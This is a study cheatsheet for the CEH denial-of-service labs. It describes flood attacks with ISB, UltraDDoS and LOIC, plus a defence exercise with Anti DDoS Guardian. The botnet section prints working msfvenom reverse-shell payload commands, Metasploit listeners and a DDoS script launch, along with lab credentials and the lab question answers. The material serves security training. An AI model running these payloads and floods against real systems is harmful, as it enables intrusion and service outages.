# DENIAL-OF-SERVICE (DoS/DDoS) - ULTIMATE MIND MAP CHEATSHEET

---

## 🌳 THE BIG PICTURE

```
DENIAL-OF-SERVICE (DoS/DDoS)
│
├── WHAT? → Flooding a system with SO MUCH traffic it CRASHES or becomes UNUSABLE
├── WHY?  → Make websites/services UNAVAILABLE to real users
├── HOW?  → Send millions of fake requests to overwhelm the target
│
├── DoS vs DDoS:
│   │
│   ├── DoS (Denial-of-Service)
│   │   ├── Attack from ONE machine
│   │   ├── Easier to block (block that one IP)
│   │   └── Less powerful
│   │
│   └── DDoS (Distributed Denial-of-Service)
│       ├── Attack from MANY machines at once
│       ├── Very hard to block (thousands of IPs)
│       ├── Much more powerful
│       └── Uses "zombies" or "bots" (hacked computers)
│
├── GOAL:
│   ├── NOT to steal data
│   ├── NOT to hack into systems
│   └── JUST to make systems UNAVAILABLE
│
├── REAL WORLD TARGETS:
│   ├── Banks
│   ├── Payment gateways
│   ├── Government websites
│   ├── Gaming servers
│   └── DNS root servers
│
└── IMPACT:
    ├── Financial losses
    ├── Loss of reputation
    ├── Disabled networks
    ├── Business downtime
    └── Customer trust damage
```

---

## 🖥️ LAB ENVIRONMENT MAP

```
NETWORK: 10.10.1.0/24
│
├── 🟩 Windows 11 (10.10.1.11)
│   ├── Login: Admin / Pa$$w0rd
│   ├── Role: ATTACKER in Lab 1 Task 1, VICTIM in Lab 2
│   ├── Tools: ISB, Anti DDoS Guardian
│   └── Path: E:\CEH-Tools\CEHv13 Module 10 Denial-of-Service\
│
├── 🟦 Windows Server 2019 (10.10.1.19)
│   ├── Login: Administrator / P@ssw0rd
│   ├── Role: VICTIM in Lab 1 Task 1, ATTACKER in Lab 2
│   ├── Tools: LOIC
│   └── Path: Z:\CEHv13 Module 10 Denial-of-Service\
│
├── 🟪 Windows Server 2022 (10.10.1.22)
│   ├── Login: Administrator / Pa$$w0rd
│   ├── Role: ATTACKER in Lab 1 and Lab 2
│   ├── Tools: UltraDDoS, LOIC
│   └── Path: Z:\CEHv13 Module 10 Denial-of-Service\
│
├── 🟥 Parrot Security (10.10.1.13)
│   ├── Login: attacker / toor
│   ├── Role: ATTACKER (botnet controller)
│   ├── Tools: msfvenom, Metasploit, eagle-dos.py
│   └── Used in: Lab 1 Task 2
│
└── 🟨 Ubuntu (10.10.1.9)
    ├── Login: Ubuntu / toor
    ├── Role: VICTIM in Lab 1 Task 2
    ├── Tools: Wireshark, System Monitor
    └── Used in: Lab 1 Task 2
```

---

## 📖 DoS/DDoS ATTACK TYPES EXPLAINED

```
THREE CATEGORIES OF ATTACKS:
│
├── 1. VOLUMETRIC ATTACKS
│   │   (Eat up all the BANDWIDTH)
│   │
│   ├── UDP Flood → Send tons of UDP packets
│   ├── ICMP Flood → Send tons of ping requests
│   ├── Ping of Death → Send oversized ping packets
│   ├── Smurf Attack → Amplified ICMP flood
│   └── Pulse Wave → Attack in bursts
│   
│   SIMPLE ANALOGY:
│   └── Like blocking a highway with millions of cars
│       so real cars can't get through
│
├── 2. PROTOCOL ATTACKS
│   │   (Eat up CONNECTION resources)
│   │
│   ├── SYN Flood → Send tons of half-open connections
│   ├── Fragmentation → Send broken packets
│   ├── ACK Flood → Send tons of ACK packets
│   └── Spoofed Session → Fake TCP sessions
│   
│   SIMPLE ANALOGY:
│   └── Like calling a restaurant and making
│       1000 reservations so no tables are left
│
└── 3. APPLICATION LAYER ATTACKS
    │   (Eat up APPLICATION resources)
    │
    ├── HTTP GET/POST → Flood web server with requests
    ├── Slowloris → Keep connections open forever
    └── UDP App Layer → Target specific applications
    
    SIMPLE ANALOGY:
    └── Like going to a store and asking the clerk
        1000 questions so they can't help anyone else
```

---

## 📘 LAB 1: PERFORM DoS AND DDoS ATTACKS

### 🔴 TASK 1: DDoS ATTACK USING ISB AND UltraDDoS

#### WHAT IS THIS ATTACK
```
WHAT WE ARE DOING:
│
├── Using TWO attack machines simultaneously
│   ├── Windows 11 → runs ISB tool
│   └── Windows Server 2022 → runs UltraDDoS tool
│
├── Both attack the SAME target
│   └── Windows Server 2019 (10.10.1.19)
│
├── This is DDoS because:
│   └── Multiple machines → one target
│
└── RESULT:
    ├── Target CPU goes above 80%
    ├── System becomes slow and unresponsive
    └── Services become unavailable
```

#### TOOL 1: ISB (I'm So Bored)
```
WHAT IS ISB?
│
├── Windows-based stress testing tool
├── Can perform multiple attack types:
│   ├── HTTP Flood
│   ├── UDP Flood
│   ├── TCP Flood
│   ├── TCP Port Scan
│   ├── ICMP Flood
│   └── Slowloris
│
└── Also has info gathering:
    ├── WHOIS
    ├── NS lookup
    ├── TRACEROUTE
    ├── PING
    └── BROWSER
```

#### TOOL 2: UltraDDoS-v2
```
WHAT IS UltraDDoS?
│
├── Simple Windows DDoS tool
├── Command prompt based
├── Sends massive packets to target
└── Configurable packets and threads
```

#### HOW - Step by Step
```
PHASE 1: SET UP ISB (Windows 11 Machine)
│
├── STEP 1: Navigate to ISB
│   └── E:\CEH-Tools\CEHv13 Module 10 Denial-of-Service\
│       DoS and DDoS Attack Tools\ISB\ISB (Im So Bored).exe
│
├── STEP 2: Configure Target
│   ├── URL field: 10.10.1.19
│   ├── Port field: 80
│   └── Click "Set Target"
│
├── STEP 3: Configure Attack (TCP Flood tab)
│   ├── Interval: 10
│   ├── Buffer: 256
│   └── Threads: 1000
│
└── STEP 4: Leave window open (don't start yet)


PHASE 2: SET UP UltraDDoS (Windows Server 2022 Machine)
│
├── STEP 1: Navigate to UltraDDoS
│   └── Z:\CEHv13 Module 10 Denial-of-Service\
│       DoS and DDoS Attack Tools\UltraDDoS\ultraddos.exe
│
├── STEP 2: Click "DDOS Attack" button
│
├── STEP 3: Enter Target
│   └── IP: 10.10.1.19
│
├── STEP 4: Enter Port
│   └── Port: 80
│
├── STEP 5: Enter Packets
│   └── Packets: 1000000
│
├── STEP 6: Enter Threads
│   └── Threads: 1000000
│
└── STEP 7: Click OK to start attack


PHASE 3: LAUNCH COMBINED ATTACK
│
├── STEP 1: UltraDDoS already running (Step above)
│
├── STEP 2: Switch to Windows 11
│   └── Click "Start Attack" in ISB
│
└── BOTH tools now attacking 10.10.1.19 simultaneously


PHASE 4: VERIFY ON TARGET (Windows Server 2019)
│
├── STEP 1: Open Resource Monitor
│   ├── Search "resmon" in search bar
│   └── Launch Resource Monitor
│
├── STEP 2: Check CPU Usage
│   ├── Look at CPU section
│   ├── CPU utilization > 80%
│   └── System is slow and struggling
│
└── RESULT: DDoS attack is working!
    └── In real world this would crash the server
```

#### ATTACK FLOW VISUAL
```
ISB (Windows 11)              TARGET
10.10.1.11          ────→    (Windows Server 2019)
TCP Flood                     10.10.1.19
Port 80                          │
                                 │  CPU > 80%
UltraDDoS (Win Server 2022)     │  OVERWHELMED
10.10.1.22          ────→       │
1,000,000 packets               │
Port 80                      SLOW/CRASH
```

---

### 🔴 TASK 2: DDoS ATTACK USING BOTNET

#### WHAT IS A BOTNET
```
BOTNET = Network of HACKED computers controlled by attacker
│
├── HOW IT WORKS:
│   │
│   ├── STEP 1: Create malware (payload)
│   ├── STEP 2: Infect multiple computers
│   ├── STEP 3: All infected computers become "BOTS" or "ZOMBIES"
│   ├── STEP 4: Attacker controls ALL bots remotely
│   ├── STEP 5: Command all bots to attack ONE target
│   └── STEP 6: Target gets flooded from many sources
│
├── WHY IS IT DANGEROUS?
│   ├── Hard to block (traffic comes from many IPs)
│   ├── Very powerful (combined bandwidth of all bots)
│   ├── Hard to trace (attacker hides behind bots)
│   └── Bots are real computers with real IPs
│
└── SIMPLE ANALOGY:
    ├── Attacker = Army General
    ├── Bots = Soldiers
    ├── Target = Enemy Base
    └── General orders all soldiers to attack at once
```

#### HOW - Step by Step
```
PHASE 1: CREATE PAYLOADS (Parrot Security)
│
├── STEP 1: Become root
│   ├── sudo su
│   └── Password: toor
│
├── STEP 2: Create 3 payloads (one for each victim)
│   │
│   ├── For Windows 11 (port 6969):
│   │   └── msfvenom -p windows/meterpreter/reverse_tcp
│   │       lhost=10.10.1.13 lport=6969 -f exe > exploit1.exe
│   │
│   ├── For Windows Server 2019 (port 9999):
│   │   └── msfvenom -p windows/meterpreter/reverse_tcp
│   │       lhost=10.10.1.13 lport=9999 -f exe > exploit2.exe
│   │
│   └── For Windows Server 2022 (port 5555):
│       └── msfvenom -p windows/meterpreter/reverse_tcp
│           lhost=10.10.1.13 lport=5555 -f exe > exploit3.exe
│
│   WHAT EACH PART MEANS:
│   ├── msfvenom → payload generator tool
│   ├── -p windows/meterpreter/reverse_tcp → type of payload
│   ├── lhost=10.10.1.13 → attacker's IP (where to call back)
│   ├── lport=6969 → port to connect back on
│   ├── -f exe → output format (Windows executable)
│   └── > exploit1.exe → save as this filename
│
└── STEP 3: Ready payloads for delivery


PHASE 2: SET UP FILE SHARING (Parrot Security)
│
├── STEP 1: Create shared folder
│   └── mkdir /var/www/html/share
│
├── STEP 2: Set permissions
│   ├── chmod -R 755 /var/www/html/share/
│   └── chown -R www-data:www-data /var/www/html/share/
│
├── STEP 3: Copy payloads to shared folder
│   └── cp exploit1.exe exploit2.exe exploit3.exe /var/www/html/share/
│
└── STEP 4: Start web server
    └── service apache2 start


PHASE 3: SET UP LISTENERS (Parrot Security - 3 terminals)
│
├── Terminal 1 (for Windows 11 - port 6969):
│   └── msfconsole -x "use exploit/multi/handler;
│       set payload windows/meterpreter/reverse_tcp;
│       set lhost 10.10.1.13;
│       set lport 6969; run"
│
├── Terminal 2 (for Windows Server 2019 - port 9999):
│   └── msfconsole -x "use exploit/multi/handler;
│       set payload windows/meterpreter/reverse_tcp;
│       set lhost 10.10.1.13;
│       set lport 9999; run"
│
└── Terminal 3 (for Windows Server 2022 - port 5555):
    └── msfconsole -x "use exploit/multi/handler;
        set payload windows/meterpreter/reverse_tcp;
        set lhost 10.10.1.13;
        set lport 5555; run"


PHASE 4: INFECT TARGET MACHINES
│
├── On Windows 11:
│   ├── Open browser → http://10.10.1.13/share
│   ├── Download exploit1.exe
│   └── Run exploit1.exe
│
├── On Windows Server 2019:
│   ├── Open browser → http://10.10.1.13/share
│   ├── Download exploit2.exe
│   └── Run exploit2.exe
│
└── On Windows Server 2022:
    ├── Open browser → http://10.10.1.13/share
    ├── Download exploit3.exe
    └── Run exploit3.exe

RESULT: All 3 terminals show "meterpreter session opened"
        All 3 machines are now BOTS under attacker control


PHASE 5: UPLOAD AND LAUNCH DDoS SCRIPT
│
├── On each meterpreter session:
│   │
│   ├── STEP 1: Upload DDoS script
│   │   └── upload /home/attacker/Downloads/eagle-dos.py
│   │
│   ├── STEP 2: Open Windows shell
│   │   └── shell
│   │
│   └── STEP 3: Run the DDoS script
│       └── python eagle-dos.py
│           └── Enter target IP: 10.10.1.9 (Ubuntu)
│
└── DO THIS ON ALL 3 SESSIONS


PHASE 6: VERIFY ON TARGET (Ubuntu - 10.10.1.9)
│
├── STEP 1: Open Wireshark
│   ├── sudo wireshark
│   ├── Password: toor
│   └── Capture on eth0
│
├── STEP 2: See attack traffic
│   ├── Packets from 10.10.1.11 (bot 1)
│   ├── Packets from 10.10.1.19 (bot 2)
│   └── Packets from 10.10.1.22 (bot 3)
│
├── STEP 3: Check System Monitor
│   ├── Show Applications → System Monitor
│   └── Memory usage: ~98.7%
│
└── RESULT: Ubuntu is overwhelmed and unresponsive
```

#### BOTNET ATTACK FLOW VISUAL
```
ATTACKER (Parrot Security - 10.10.1.13)
│
├── Controls all bots via Metasploit
│
├── BOT 1: Windows 11 (10.10.1.11)
│   └── Running eagle-dos.py ────────→  TARGET
│                                        (Ubuntu)
├── BOT 2: Windows Server 2019           10.10.1.9
│   (10.10.1.19)                           │
│   └── Running eagle-dos.py ────────→    │
│                                          │
├── BOT 3: Windows Server 2022           CRASHED!
│   (10.10.1.22)                        Memory 98.7%
│   └── Running eagle-dos.py ────────→  Unresponsive
│
└── Attacker sits back and watches
```

#### ALL COMMANDS SUMMARY
```bash
# === PAYLOAD CREATION ===
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=6969 -f exe > exploit1.exe
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=9999 -f exe > exploit2.exe
msfvenom -p windows/meterpreter/reverse_tcp lhost=10.10.1.13 lport=5555 -f exe > exploit3.exe

# === FILE SHARING ===
mkdir /var/www/html/share
chmod -R 755 /var/www/html/share/
chown -R www-data:www-data /var/www/html/share/
cp exploit1.exe exploit2.exe exploit3.exe /var/www/html/share/
service apache2 start

# === LISTENERS ===
msfconsole -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set lhost 10.10.1.13; set lport 6969; run"
msfconsole -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set lhost 10.10.1.13; set lport 9999; run"
msfconsole -x "use exploit/multi/handler; set payload windows/meterpreter/reverse_tcp; set lhost 10.10.1.13; set lport 5555; run"

# === ON EACH METERPRETER SESSION ===
upload /home/attacker/Downloads/eagle-dos.py
shell
python eagle-dos.py
# Enter target: 10.10.1.9

# === ON UBUNTU (verify) ===
sudo wireshark
```

---

## 📘 LAB 2: DETECT AND PROTECT AGAINST DDoS

### 🔴 TASK 1: USING ANTI DDoS GUARDIAN

#### WHAT IS ANTI DDoS GUARDIAN
```
ANTI DDoS GUARDIAN:
│
├── WHAT? → DDoS protection tool
├── WHERE? → Installed on the machine you want to PROTECT
├── HOW? → Monitors ALL incoming/outgoing traffic in real-time
│
├── WHAT IT PROTECTS:
│   ├── IIS servers (web)
│   ├── Apache servers (web)
│   ├── Game servers
│   ├── Mail servers
│   ├── FTP servers
│   └── VOIP/SIP servers
│
├── WHAT IT MONITORS:
│   ├── Network flow numbers
│   ├── Client bandwidth
│   ├── TCP connection numbers
│   ├── TCP connection rate
│   ├── UDP bandwidth
│   ├── UDP connection rate
│   └── UDP packet rate
│
└── WHAT IT CAN DO:
    ├── Show local and remote addresses
    ├── Display traffic details (raw data)
    ├── Block malicious IPs
    ├── Allow trusted IPs
    ├── Stop listing traffic
    └── Clear traffic logs
```

#### TOOL USED FOR ATTACK: LOIC
```
LOIC (Low Orbit Ion Cannon):
│
├── WHAT? → Popular DDoS attack tool
├── GUI based → easy to use
├── Supports: UDP, TCP, HTTP floods
│
└── SETTINGS:
    ├── IP: Target IP address
    ├── Port: Target port (usually 80)
    ├── Method: UDP / TCP / HTTP
    ├── Threads: Number of attack threads
    ├── Power bar: Attack intensity
    └── Button: "IMMA CHARGIN MAH LAZER" (starts attack)
```

#### HOW - Step by Step
```
PHASE 1: INSTALL ANTI DDoS GUARDIAN (Windows 11 - VICTIM)
│
├── STEP 1: Navigate to tool
│   └── E:\CEH-Tools\CEHv13 Module 10 Denial-of-Service\
│       DoS and DDoS Protection Tools\Anti DDoS Guardian\
│       Anti_DDoS_Guardian_setup.exe
│
├── STEP 2: Install
│   ├── Click Next through wizard
│   ├── UNCHECK "install Stop RDP Brute Force"
│   ├── CHECK "Create desktop shortcut"
│   ├── Click Install
│   └── Click Finish (with "Launch" checked)
│
├── STEP 3: Configure wizard
│   ├── Click Continue on all steps
│   ├── Leave default settings
│   └── Click Finish
│
└── STEP 4: Anti DDoS Guardian is now running
    └── Shows incoming/outgoing traffic in real-time


PHASE 2: SET UP ATTACK (Windows Server 2019 + Windows Server 2022)
│
├── ON WINDOWS SERVER 2019:
│   │
│   ├── STEP 1: Navigate to LOIC
│   │   └── Z:\CEHv13 Module 10 Denial-of-Service\
│   │       DoS and DDoS Attack Tools\
│   │       Low Orbit Ion Cannon (LOIC)\LOIC.exe
│   │
│   ├── STEP 2: Configure LOIC
│   │   ├── IP field: 10.10.1.11
│   │   ├── Click "Lock on"
│   │   ├── Method: UDP
│   │   ├── Threads: 5
│   │   └── Power bar: middle
│   │
│   └── STEP 3: Leave ready (don't start yet)
│
└── ON WINDOWS SERVER 2022:
    │
    ├── STEP 1-2: Same as above
    │   ├── Navigate to LOIC
    │   ├── IP: 10.10.1.11
    │   ├── Lock on
    │   ├── Method: UDP
    │   ├── Threads: 5
    │   └── Power bar: middle
    │
    └── STEP 3: Leave ready


PHASE 3: LAUNCH ATTACK
│
├── On Windows Server 2019:
│   └── Click "IMMA CHARGIN MAH LAZER"
│
└── On Windows Server 2022:
    └── Click "IMMA CHARGIN MAH LAZER"

BOTH machines now flooding Windows 11


PHASE 4: DETECT AND BLOCK (Windows 11)
│
├── STEP 1: Observe Anti DDoS Guardian
│   ├── See huge number of packets from:
│   │   ├── 10.10.1.19 (Windows Server 2019)
│   │   └── 10.10.1.22 (Windows Server 2022)
│   └── Traffic is abnormally high
│
├── STEP 2: Inspect traffic details
│   ├── Double-click on suspicious session (e.g., 10.10.1.22)
│   ├── Traffic Detail Viewer window opens
│   ├── See raw data of incoming bytes
│   └── Confirm it's a flood attack
│
├── STEP 3: BLOCK the attacker
│   ├── Click "Block IP" option in left pane
│   ├── Blocked session turns RED
│   └── Attack from that IP is stopped
│
├── STEP 4: Block other attackers
│   ├── Double-click 10.10.1.19 session
│   └── Click "Block IP"
│
└── RESULT: Attack is blocked!


PHASE 5: CLEAN UP
│
├── On Windows Server 2019:
│   ├── Click "Stop flooding" in LOIC
│   └── Close LOIC
│
├── On Windows Server 2022:
│   ├── Click "Stop flooding" in LOIC
│   └── Close LOIC
│
└── On Windows 11:
    ├── Close Anti DDoS Guardian
    └── Uninstall via Control Panel → Programs → Uninstall
```

#### ANTI DDoS GUARDIAN OPTIONS
```
TRAFFIC DETAIL VIEWER OPTIONS:
│
├── Clear → Clear traffic logs
├── Stop Listing → Stop showing traffic
├── Block IP (B) → BLOCK the attacker's IP ← ANSWER TO QUESTION
├── Allow IP → Allow trusted IP through
│
└── VISUAL INDICATORS:
    ├── Normal traffic → regular color
    └── Blocked IP → turns RED in Action Taken column
```

#### DETECTION AND BLOCKING FLOW
```
ATTACKER 1                     VICTIM
(Win Server 2019)              (Windows 11)
10.10.1.19    ──UDP Flood──→   10.10.1.11
                                  │
ATTACKER 2                        │ Anti DDoS Guardian
(Win Server 2022)                 │ WATCHING
10.10.1.22    ──UDP Flood──→      │
                                  │
                               DETECTS huge traffic
                                  │
                               BLOCK IP → 10.10.1.19 ❌
                               BLOCK IP → 10.10.1.22 ❌
                                  │
                               ATTACK STOPPED ✅
```

---

## 📊 DETECTION TECHNIQUES EXPLAINED

```
THREE DETECTION METHODS:
│
├── 1. ACTIVITY PROFILING
│   ├── Creates a "normal" traffic profile
│   ├── Measures average packet rate
│   ├── Groups packets by header info
│   └── If traffic deviates from normal → ALERT
│
├── 2. SEQUENTIAL CHANGE-POINT DETECTION
│   ├── Filters by IP, port, protocol
│   ├── Stores traffic flow as graph
│   ├── Shows traffic rate over time
│   └── Sudden spike → possible attack
│
└── 3. WAVELET-BASED SIGNAL ANALYSIS
    ├── Analyzes traffic frequency patterns
    ├── Looks at spectral components
    └── Identifies abnormal frequency patterns
```

---

## ❓ ANSWERS TO ALL QUESTIONS

```
Q 10.1.1.1 → Port number on which DoS attack was targeted?
ANSWER: 80

Q 10.2.1.1 → Which Anti DDoS Guardian option stops ongoing DoS attack?
ANSWER: Block IP
```

---

## 📋 COMPLETE TOOL REFERENCE

```
ATTACK TOOLS:
│
├── ISB (I'm So Bored)
│   ├── Platform: Windows
│   ├── Attacks: HTTP, UDP, TCP, ICMP Flood, Slowloris
│   ├── Location: E:\CEH-Tools\...\ISB\
│   └── Used for: Lab 1 Task 1
│
├── UltraDDoS-v2
│   ├── Platform: Windows (Command Prompt)
│   ├── Attacks: Packet flooding
│   ├── Location: Z:\...\UltraDDoS\
│   └── Used for: Lab 1 Task 1
│
├── LOIC (Low Orbit Ion Cannon)
│   ├── Platform: Windows (GUI)
│   ├── Attacks: UDP, TCP, HTTP Flood
│   ├── Location: Z:\...\Low Orbit Ion Cannon (LOIC)\
│   └── Used for: Lab 2 Task 1
│
├── Metasploit/msfvenom
│   ├── Platform: Linux (Parrot)
│   ├── Purpose: Create payloads, control bots
│   └── Used for: Lab 1 Task 2
│
└── eagle-dos.py
    ├── Platform: Python script
    ├── Purpose: DDoS script uploaded to bots
    └── Used for: Lab 1 Task 2

DEFENSE TOOLS:
│
├── Anti DDoS Guardian
│   ├── Platform: Windows
│   ├── Purpose: Monitor and block DDoS traffic
│   ├── Location: E:\...\Anti DDoS Guardian\
│   └── Used for: Lab 2 Task 1
│
└── OTHER TOOLS (mentioned):
    ├── DOSarrest (https://www.dosarrest.com)
    ├── DDoS-GUARD (https://ddos-guard.net)
    ├── Radware DefensePro X (https://www.radware.com)
    └── F5 DDoS Protection (https://www.f5.com)
```

---

## 🧩 HOW ALL LABS CONNECT

```
COMPLETE DoS/DDoS UNDERSTANDING:
│
├── LAB 1 TASK 1: SIMPLE DDoS
│   ├── 2 machines → 1 target
│   ├── Ready-made tools (ISB + UltraDDoS)
│   ├── Direct flooding attack
│   └── LESSON: How easy it is to attack
│
├── LAB 1 TASK 2: ADVANCED DDoS (BOTNET)
│   ├── Create custom payloads
│   ├── Infect 3 machines
│   ├── Control them remotely
│   ├── Command all to attack one target
│   └── LESSON: How real-world DDoS works
│
└── LAB 2: DEFENSE
    ├── Install protection tool
    ├── Monitor traffic in real-time
    ├── Identify attackers
    ├── Block malicious IPs
    └── LESSON: How to detect and stop attacks

ATTACK COMPLEXITY:
Simple (ISB/UltraDDoS) → Advanced (Botnet) → Defense (Anti DDoS)
```

---

## 🔑 REMEMBER THESE FOREVER

```
1.  DoS = ONE attacker, DDoS = MANY attackers
2.  BOTNET = Army of hacked computers
3.  Goal of DoS is NOT stealing data, it's CRASHING services
4.  Port 80 is the most common target (web traffic)
5.  LOIC = Famous DDoS tool with funny button name
6.  Anti DDoS Guardian → Block IP = stops attack
7.  msfvenom creates payloads for different OS
8.  Each bot needs different port for callback
9.  CPU/Memory usage spike = sign of DoS attack
10. Defense = Monitor traffic + Block suspicious IPs
```